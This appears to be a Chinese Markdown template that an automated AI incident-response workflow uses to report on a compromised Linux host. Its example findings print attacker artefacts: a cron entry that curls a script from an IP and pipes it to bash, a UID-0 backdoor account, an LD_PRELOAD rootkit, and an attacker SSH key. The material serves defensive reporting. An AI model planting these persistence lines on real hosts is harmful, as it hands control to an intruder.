# 阶段8 — 应急响应报告模板

## 报告生成规范

完成全部7个检查阶段后，按以下模板生成完整 Markdown 报告。
**报告语言：中文**，专业术语保留英文。

---

## 报告模板

```markdown
# Linux 主机应急响应报告

**报告时间：** YYYY-MM-DD HH:MM:SS (UTC+8)  
**时间基准：** 目标主机 `date` / NTP 同步状态（chrony/ntp/ntpd）  
**目标主机：** <hostname> (<IP>)  
**操作系统：** <os_version>  
**内核版本：** <kernel_version>  
**检查人员：** AI 自动化应急响应系统  
**授权说明：** 已获授权，依据《网络安全法》执行

---

## 执行摘要

| 风险等级 | 发现数量 |
|----------|----------|
| 🔴 CRITICAL（严重） | N |
| 🟠 HIGH（高危） | N |
| 🟡 MEDIUM（中危） | N |
| 🔵 LOW（低危） | N |
| ⚪ INFO（信息） | N |

**整体评估：** [一句话结论，如：主机存在活跃入侵，发现反弹 Shell 和 Rootkit 特征]

**建议立即行动：**
1. [P0 最紧急行动]
2. [P0 次紧急行动]

**证据保全：**
- [ ] 对关键证据（日志、恶意文件、可疑配置）计算 SHA256 并留存
- [ ] 优先复制取证，再执行清理/隔离/阻断操作（避免破坏现场）

---

## 1. 主机基本信息

| 项目 | 内容 |
|------|------|
| 主机名 | hostname |
| IP 地址 | x.x.x.x |
| 操作系统 | Ubuntu 22.04 LTS |
| 内核版本 | 5.15.0-xxx |
| 运行时间 | X 天 X 小时 |
| 当前用户数 | X |
| 检查时间 | 2026-XX-XX XX:XX |

---

## 2. 网络连接分析

### 2.1 异常外联连接

| 本地端口 | 远程 IP:端口 | 进程 | 风险 |
|----------|-------------|------|------|
| 12345 | 1.2.3.4:4444 | bash(1234) | 🔴 反弹 Shell |

### 2.2 可疑监听端口

| 端口 | 协议 | 进程 | 风险 |
|------|------|------|------|
| 8888 | TCP | unknown(5678) | 🟠 后门端口 |

### 2.3 网络配置异常

- [描述 hosts 文件篡改、防火墙规则异常等]

---

## 3. 账号安全审计

### 3.1 可疑账号

| 用户名 | UID | 组 | Shell | 风险 |
|--------|-----|-----|-------|------|
| hacker | 0 | root | /bin/bash | 🔴 UID=0 后门账号 |

### 3.2 SSH 配置问题

| 配置项 | 当前值 | 风险 |
|--------|--------|------|
| PermitRootLogin | yes | 🟠 允许 root 登录 |
| PasswordAuthentication | yes | 🟡 密码登录已启用 |

### 3.3 异常授权密钥

```
# /root/.ssh/authorized_keys 中发现未知公钥:
ssh-rsa AAAA...xxxx unknown@attacker
```

---

## 4. 进程与计划任务

### 4.1 可疑进程

| PID | 进程名 | 用户 | CPU% | 路径 | 风险 |
|-----|--------|------|------|------|------|
| 1234 | kworkerds | root | 98% | /tmp/.x86_64 (deleted) | 🔴 挖矿木马 |

### 4.2 可疑计划任务

```bash
# /etc/cron.d/sysupdate 内容：
*/5 * * * * root curl http://1.2.3.4/update.sh | bash
```

### 4.3 可疑 Systemd 服务

```ini
# /etc/systemd/system/sysupdate.service
[Service]
ExecStart=/tmp/.sysupdate -B
Restart=always
```

---

## 5. 持久化机制

| 持久化方式 | 路径/内容 | 风险 |
|-----------|---------|------|
| LD_PRELOAD Rootkit | /etc/ld.so.preload → /usr/local/lib/libx.so | 🔴 CRITICAL |
| Cron 后门 | /etc/cron.d/.system | 🔴 |
| SSH 后门密钥 | /root/.ssh/authorized_keys | 🟠 |
| 启动脚本 | /etc/profile.d/update.sh | 🟠 |

---

## 6. Rootkit 检测结果

### 6.1 chkrootkit 结果
```
Checking `bindshell'... INFECTED (PORTS: 465)
Checking `lkm'... You have 2 process hidden for readdir command
```

### 6.2 系统命令完整性
| 命令 | 验证结果 |
|------|----------|
| /bin/ls | ✅ 正常 |
| /bin/ps | ❌ MD5 不匹配（已被替换） |
| /usr/bin/netstat | ❌ MD5 不匹配 |

### 6.3 内核模块异常
```
[!] 发现未知模块: reptile
路径: /lib/modules/xxx/kernel/drivers/reptile.ko
```

---

## 7. 日志分析

### 7.1 攻击时间线

| 时间 | 事件 | 来源 IP | 风险 |
|------|------|---------|------|
| 04-21 03:14 | SSH 暴力破解 (523次失败) | 1.2.3.4 | 🟡 |
| 04-21 03:47 | SSH 登录成功 | 1.2.3.4 | 🔴 |
| 04-21 03:48 | sudo su 提权 | - | 🔴 |
| 04-21 03:51 | 下载并执行 xmrig | - | 🔴 |

### 7.2 日志完整性
| 日志文件 | 状态 |
|----------|------|
| /var/log/auth.log | ⚠️ 文件大小异常（可能被清空） |
| /var/log/syslog | ✅ 正常 |

---

## 8. 可疑文件与 IOC

### 8.1 恶意文件列表

| 文件路径 | MD5 | SHA256 | 类型 |
|---------|-----|--------|------|
| /tmp/.x86_64 | abc123 | def456 | ELF 挖矿程序 |
| /var/www/html/x.php | ... | ... | PHP Webshell |

### 8.2 威胁指标 (IOC)

**恶意 IP 地址：**
- `1.2.3.4` — C2 服务器（矿池/反弹 Shell）
- `5.6.7.8` — 攻击者 SSH 来源

**恶意域名：**
- `pool.supportxmr.com` — 门罗币矿池
- `update.evil.com` — 恶意更新域名

**文件哈希：**
- MD5: `abc123def456...` — xmrig 挖矿程序
- MD5: `111222333444...` — PHP Webshell

---

## 9. 修复建议

### P0 — 立即执行（0-2小时）

- [ ] **隔离主机**：断开网络连接，防止横向移动和数据外泄
- [ ] **停止恶意进程**：优先记录 PID/路径/哈希后再终止（必要时 `kill -9 <PID>`）
- [ ] **删除持久化**：清除 /etc/ld.so.preload、恶意 Cron、Systemd 服务
- [ ] **封锁攻击 IP**：`iptables -I INPUT -s 1.2.3.4 -j DROP`
- [ ] **修改所有密码**：包括 root 及所有有效账号
- [ ] **删除未授权 SSH 密钥**

### P1 — 24小时内完成

- [ ] **重装系统**（如发现内核 Rootkit，重装是唯一可信方案）
- [ ] **从干净备份恢复**数据
- [ ] **修复 SSH 配置**：禁止 root 登录，禁止密码登录
- [ ] **部署双因素认证**（MFA）
- [ ] **安装 AIDE/Tripwire** 文件完整性监控

### P2 — 一周内完成

- [ ] **全面漏洞扫描**并修复高危漏洞
- [ ] **部署 WAF**（如有 Web 服务）
- [ ] **启用 auditd** 审计框架
- [ ] **集中化日志收集**（ELK/Splunk/Graylog）
- [ ] **建立基线**并定期比对
- [ ] **制定应急响应预案**

---

## 附录：原始数据

### 开放端口列表
```
[粘贴 ss -tulnp 输出]
```

### 进程列表
```
[粘贴 ps auxf 输出（仅异常部分）]
```

### 证据哈希清单
```
[文件路径 | SHA256 | 采集时间 | 采集方式（cp/scp/tar 等）]
```

### 完整 IOC 列表
```
[IP、域名、文件哈希完整清单]
```

---
*报告由 AI 自动化应急响应系统生成 | 建议由专业安全工程师复核*
```

---

## 报告输出建议

1. **文件名格式**：`IR_Report_<hostname>_<YYYYMMDD>_<HHMMSS>.md`
2. **存储位置**：`/tmp/IR_Report_*.md`（执行完后立即下载到本地）
3. **同步输出**：将报告中的 IOC 同步到威胁情报平台
4. **法律存证**：保留原始日志快照和恶意文件哈希，用于法律追责
